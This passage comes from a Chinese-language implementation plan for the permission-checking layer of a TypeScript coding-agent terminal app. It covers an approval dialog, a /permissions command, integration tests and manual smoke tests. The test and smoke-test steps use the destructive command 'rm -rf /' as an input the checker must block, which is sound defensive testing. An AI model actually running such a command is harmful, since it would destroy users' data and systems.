             argsSummary: checkerRef.current!.describeToolAction(toolName, args),
             reason: decision.reason,
           });
         });
       },
     });
     ```
   - **abort 协同（N4）**：在既有 `abort()`/`handleInterrupt` 路径（或 `agentRunner.abort` 调用处）前插入：
     ```ts
     if (permissionResolveRef.current) {
       permissionResolveRef.current('deny');
       permissionResolveRef.current = null;
       setPermissionRequest(null);
     }
     ```
     确保 HITL Promise 在用户 Ctrl+C 时不悬挂。
   - `useKeyboardInput` 调用增 `permissionDialogOpen={permissionRequest !== null}`。
   - JSX 条件渲染（紧邻 `<PlanApprovalDialog>`，约 line 428-434）：
     ```tsx
     {permissionRequest && (
       <PermissionDialog
         toolName={permissionRequest.toolName}
         argsSummary={permissionRequest.argsSummary}
         reason={permissionRequest.reason}
         onSelect={(action) => {
           permissionResolveRef.current?.(action);
           permissionResolveRef.current = null;
           setPermissionRequest(null);
         }}
       />
     )}
     ```

**验证：** `npm run build` 通过；HITL 弹窗与 abort 协同在 T13 端到端验证。

---

## T13: commands/permissions/ — /permissions 斜杠命令

**文件：** `src/commands/permissions/index.ts`、`src/commands/permissions/permissions.ts`、`src/commands/types.ts`、`src/commands/index.ts`
**依赖：** T6
**步骤：**
1. `src/commands/types.ts`：`CommandContext`（line 76-101）增字段 `setPermissionMode: (mode: PermissionMode) => void;`（在 `enterPlanMode` 附近，注释「设置任意权限模式，供 /permissions mode 用」）。
2. `src/commands/permissions/index.ts`（新建，仿 `plan/index.ts`）：
   ```ts
   import type { SlashCommand } from '../types.js';
   const permissions: SlashCommand = {
     type: 'local',
     name: 'permissions',
     aliases: ['perm'],
     description: '查看或设置权限模式（/permissions [mode <default|acceptEdits|plan|bypassPermissions>]）',
     load: () => import('./permissions.js').then((m) => ({ handler: m.handler })),
   };
   export default permissions;
   ```
3. `src/commands/permissions/permissions.ts`（新建，仿 `plan/plan.ts`）：
   ```ts
   import type { PermissionMode } from '../../conversation/session.js';
   import type { LocalCommandHandler } from '../types.js';
   const VALID_MODES: PermissionMode[] = ['default', 'acceptEdits', 'plan', 'bypassPermissions'];
   export const handler: LocalCommandHandler = (ctx, rawArgs) => {
     // 解析参数（按既有命令的参数获取约定，参考 status/status.ts 的取参方式）
     const args = (rawArgs ?? '').trim().split(/\s+/);
     if (args[0] === 'mode' && args[1]) {
       if (VALID_MODES.includes(args[1] as PermissionMode)) {
         ctx.setPermissionMode(args[1] as PermissionMode);
         return `权限模式已切换为 ${args[1]}`;
       }
       return `未知模式 '${args[1]}'。有效值：${VALID_MODES.join(', ')}`;
     }
     return `当前权限模式：${ctx.permissionMode}\n用法：/permissions mode <${VALID_MODES.join('|')}>`;
   };
   ```
   **注：** `LocalCommandHandler` 签名是 `(ctx) => void | string`，参数获取需通过 ctx 或第二参数——核对 `status.ts`/`plan.ts` 的取参方式（plan.ts 未取参，status.ts 可能取）。若 handler 无第二参数，则命令参数通过 ctx 上的额外字段（如 `ctx.commandArgs`）或既有约定获取；按实际签名调整。
4. `src/commands/index.ts`：增 `import permissions from './permissions/index.js';`（line 24 后）与 `BUILTIN_COMMANDS` 数组增 `permissions`（line 41 前）。
5. `src/tui/app.tsx`：构造 `CommandContext` 处（注入 `enterPlanMode` 的附近）增 `setPermissionMode: (m) => { chat.session.setPermissionMode(m); bumpMode(); }`（`bumpMode` 是既有强制重渲染机制）。

**验证：** `npm run build` 通过；`/permissions` 命令在 T15 端到端验证。

---

## T14: tests/agent/agent-permissions.test.ts — Agent 集成测试

**文件：** `tests/agent/agent-permissions.test.ts`
**依赖：** T9, T10
**步骤：**
1. 复用 `agent.test.ts` 的 `FakeProvider`（implements `Provider`）+ `StubTool`（implements `Tool`，带 `executed` 标志）+ `collectEvents` helper 模式。
2. `it('deny 结构化回灌不中断 Loop')`：FakeProvider 脚本让模型请求一个会被 checker deny 的工具（如 `Bash rm -rf /`）；构造 `Agent` 注入真实 `PermissionChecker`；`collectEvents` 后断言：含 `tool_result` 且 `result.isError === true`、`result.output` 含 'Permission denied' 与中文安全提示；`StubTool.executed === false`；含 `turn_complete`（Loop 继续）。
3. `it('ask 桥接：allow 落执行')`：mock `onPermissionRequest` 返回 `'allow'`；模型请求 `WriteFile`（default 模式下 ask）；断言 `StubTool.executed === true`、`tool_result` 非错误。
4. `it('ask 桥接：deny 回灌')`：mock `onPermissionRequest` 返回 `'deny'`；断言 `result.isError === true`、`result.output === 'Permission denied by user'`、`StubTool.executed === false`。
5. `it('ask 桥接：allowAlways 落盘 + 立即生效')`：mock 返回 `'allowAlways'`；断言 `<workDir>/.smcode/permissions.local.json` 出现规则；同一 Agent（或新 Agent 同 checker）后续同调用直接 allow（不弹 HITL——通过断言 `onPermissionRequest` 第二次未被调用）。
6. `it('ask 桥接：allowSession 进程内白名单')`：mock 第一次返回 `'allowSession'`；第二次同调用 mock `onPermissionRequest` 不应被调用（Layer 4b 命中）；断言第二次 `StubTool.executed === true`。
7. `it('read 批并发不退化')`：FakeProvider 一次请求 5 个 `ReadFile`；default 模式 read 全 allow；断言 5 个 `tool_result` 都非错误、`StubTool.executed` 累计 5 次、`onPermissionRequest` 未被调用。
8. `it('单批 deny 与 allow 各自独立、按 toolCallId 配对')`：FakeProvider 一次请求 [ReadFile(合法), WriteFile(沙箱外), ReadFile(合法)]；断言 3 个 `tool_result` 按 toolCallId 顺序配对，中间项 `isError === true`、前后项正常。

**验证：** `bun test tests/agent/agent-permissions.test.ts` 全绿。

---

## T15: 全量校验 + 端到端冒烟

**文件：** 无（运行验证）
**依赖：** T1-T14 全部完成
**步骤：**
1. `npm run build`（`tsc -p tsconfig.json`）全仓库 0 类型错误。
2. `npm test`（`bun test`）全部用例通过：含新增 `tests/permissions/checker.test.ts`、`tests/agent/agent-permissions.test.ts`，既有 `tests/agent/*.test.ts`、`tests/conversation/permission-mode.test.ts` 等。
3. **手动冒烟**（`npm start` 启动 TUI）：
   - default 模式让模型写一个新文件 → 弹 `PermissionDialog`（4 选 1）。
   - Shift+Tab 切到 bypassPermissions（⚡ 红色）→ 再让模型跑 `ls` 直接执行不弹窗。
   - bypassPermissions 下让模型跑 `rm -rf /` → 仍被 Layer 3 拦下、回灌错误。
   - HITL 弹窗时按 Esc → Dialog 消失、Agent 回灌 deny、Loop 继续。
   - HITL 弹窗时按 Ctrl+C → Dialog 消失、Agent interrupted 退出、不悬挂；再发消息可继续。
   - `/permissions` 看当前模式 + 用法；`/permissions mode plan` 切到 plan；`/permissions mode garbage` 提示有效列表。
   - plan 模式让模型创建 `.smcode/plans/p1.md` 直接 allow；写其他文件仍 deny（Layer 1 回归）。
4. 跨协议一致（N6）：`grep -nE "from '\.\./provider/" src/permissions/ src/agent/agent.ts` 应无具体 provider 客户端引用（仅 `ToolCall`/`Provider` 类型可）。

**验证：** build + test 全绿 + 手动冒烟 7 条场景通过。

---

## 执行顺序

```text
T1 (types) ─┬─→ T2 (constants) ─┬─→ T3 (sandbox) ─┐
            │                   ├─→ T4 (rule-engine)┤
            │                   └──────────────────┴─→ T5 (checker) ─┬─→ T8 (checker.test) ──────────┐
            │                                                        ├─→ T9 (agent 接入) ─┬─→ T10 (既有测试适配) ─┐
            │                                                        │                     ├─→ T14 (agent-perm.test)┤
            │                                                        │                     └───────────────────────┴─→ T15 (全量+冒烟)
            │                                                        └─→ T11 (Dialog) ──→ T12 (app 桥接) ─┘
T6 (session PermissionMode) ──→ T7 (modes/theme) ───────────────────────────────────────────────────────┘
                                    └──→ T13 (/permissions 命令) ───────────────────────────────────────┘
```

**依赖说明：**
- T1 是所有 permissions 模块的根（纯类型，无依赖）。
- T2/T3/T4 各依赖 T1，互相独立，可并行。
- T5 依赖 T2/T3/T4（checker 组合三者）。
- T6（session 类型扩展）独立，是 T7/T13 的前置。
- T7（modes/theme）依赖 T6；T13（/permissions 命令）依赖 T6。
- T8（checker 测试）依赖 T5。
- T9（agent 接入）依赖 T5 + T6。
- T10（既有测试适配）依赖 T9。
- T11（Dialog）依赖 T1（仅类型）。
- T12（app 桥接）依赖 T5 + T9 + T11。
- T14（agent-perm 测试）依赖 T9 + T10。
- T15（全量收尾）依赖全部。
